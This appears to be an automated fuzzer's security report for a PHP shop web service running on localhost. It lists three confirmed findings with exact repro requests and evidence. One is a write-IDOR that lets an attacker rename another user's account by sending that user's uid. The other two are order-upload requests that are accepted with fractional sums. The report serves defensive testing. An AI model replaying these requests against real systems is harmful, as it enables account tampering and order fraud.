# Fuzzer report — Shuyun123-AppShopService

- Run id: `20261202-233135`
- LLM: **enabled**
- Seed: `1337`

> **Black-box mode.** No answer key was supplied, so precision/recall/FP are not computed. Below are the findings the oracles confirmed with a live re-run — each is a real, reproducible effect, not a labelled hit.

## Confirmed findings per class

| class | confirmed |
|---|---|
| logic_param | 2 |
| write_idor | 1 |
| **total** | 3 |

## Vulnerable endpoints & candidate parameters

| class | endpoint | parameter / field | abusive value | oracle |
|---|---|---|---|---|
| write_idor | `POST /index.php/Home/Index/updateUserSettingName` | `value` | `fz-victim-idorfuzz-b` | write_idor |
| logic_param | `POST http://localhost:9088/index.php/Home/Index/uploadOrder` | `sum` | `0.01` | invariant |
| logic_param | `POST http://localhost:9088/index.php/Home/Index/uploadOrder` | `sum` | `1e-08` | invariant |

## Confirmed findings (with evidence)

### write_idor — write-idor-1
- oracle: `write_idor`
- endpoint: `POST /index.php/Home/Index/updateUserSettingName`
- candidate parameter/field: `value` = `fz-victim-idorfuzz-b`
- detail: attacker (attacker) changed victim's 'userName' 'fz-victim-idorfuzz' -> 'fz-victim-idorfuzz-b' (sent 'fz-victim-idorfuzz-b', set) at /index.php/Home/Index/updateUserSettingName via body field 'uid'='39'
- repro:
  1. As victim: GET /index.php/Home/Index/login?phone=13800000002&password=Passw0rd123 -> 'userName' = 'fz-victim-idorfuzz'
  2. As attacker: POST /index.php/Home/Index/updateUserSettingName with body['uid']='39' (not the attacker's own id) and 'value'='fz-victim-idorfuzz-b'
  3. As victim: GET /index.php/Home/Index/login?phone=13800000002&password=Passw0rd123 -> 'userName' = 'fz-victim-idorfuzz-b' = write-IDOR (attacker modified another user's object via a request body field)
- evidence:

  ```json
  owner_baseline: {'status': 200, 'size': 75, 'body': {'uid': '39', 'iconImg': None, 'signName': None, 'userName': 'fz-victim-idorfuzz'}}
  attacker_write_request: {'method': 'POST', 'url': 'http://localhost:9088/index.php/Home/Index/updateUserSettingName', 'identity': 'attacker', 'body': {'uid': '39', 'type': 1, 'value': 'fz-victim-idorfuzz-b'}}
  attacker_write_response: {'status': 200, 'size': 4, 'body': '0200'}
  owner_readback_response: {'status': 200, 'size': 77, 'body': {'uid': '39', 'iconImg': None, 'signName': None, 'userName': 'fz-victim-idorfuzz-b'}}
  ```

### logic_param — logic-3
- oracle: `invariant`
- endpoint: `POST http://localhost:9088/index.php/Home/Index/uploadOrder`
- candidate parameter/field: `sum` = `0.01`
- detail: invariant 'sum >= 1' broken: server accepted sum=0.01 and completed the flow
- repro:
  1. POST /index.php/Home/Index/uploadOrder
  2. GET /index.php/Home/Index/getAllOrderData?uid=38
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9088/index.php/Home/Index/uploadOrder', 'identity': 'attacker', 'body': {'pid': 6, 'uid': 38, 'sum': 0.01}}
  mutating_response: {'status': 200, 'size': 4, 'body': '0200'}
  final_response: {'status': 200, 'size': 2731, 'body': [{'bid': '167', 'price': '3999.00', 'sum': '1', 'total': '1999.50', 'isPay': '0', 'isDeliver': '0', 'isComment': '0', 'type': '0', 'carrieroperator': '0', 'color': '0', 'storage': '0', 'productName': 'iPhone 6s', 'uid': '38', 'pid': '6', 'img': 'http://www.anumbrella.net/App/AppShopService/Uploads/img/5751585bb372f.jpg'}, {'bid': '168', 'price': '3999.00', 'su…
  ```

### logic_param — logic-5
- oracle: `invariant`
- endpoint: `POST http://localhost:9088/index.php/Home/Index/uploadOrder`
- candidate parameter/field: `sum` = `1e-08`
- detail: invariant 'sum >= 1' broken: server accepted sum=1e-08 and completed the flow
- repro:
  1. POST /index.php/Home/Index/uploadOrder
  2. GET /index.php/Home/Index/getAllOrderData?uid=38
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9088/index.php/Home/Index/uploadOrder', 'identity': 'attacker', 'body': {'pid': 6, 'uid': 38, 'sum': 1e-08}}
  mutating_response: {'status': 200, 'size': 4, 'body': '0200'}
  final_response: {'status': 200, 'size': 3028, 'body': [{'bid': '167', 'price': '3999.00', 'sum': '1', 'total': '1999.50', 'isPay': '0', 'isDeliver': '0', 'isComment': '0', 'type': '0', 'carrieroperator': '0', 'color': '0', 'storage': '0', 'productName': 'iPhone 6s', 'uid': '38', 'pid': '6', 'img': 'http://www.anumbrella.net/App/AppShopService/Uploads/img/5751585bb372f.jpg'}, {'bid': '168', 'price': '3999.00', 'su…
  ```
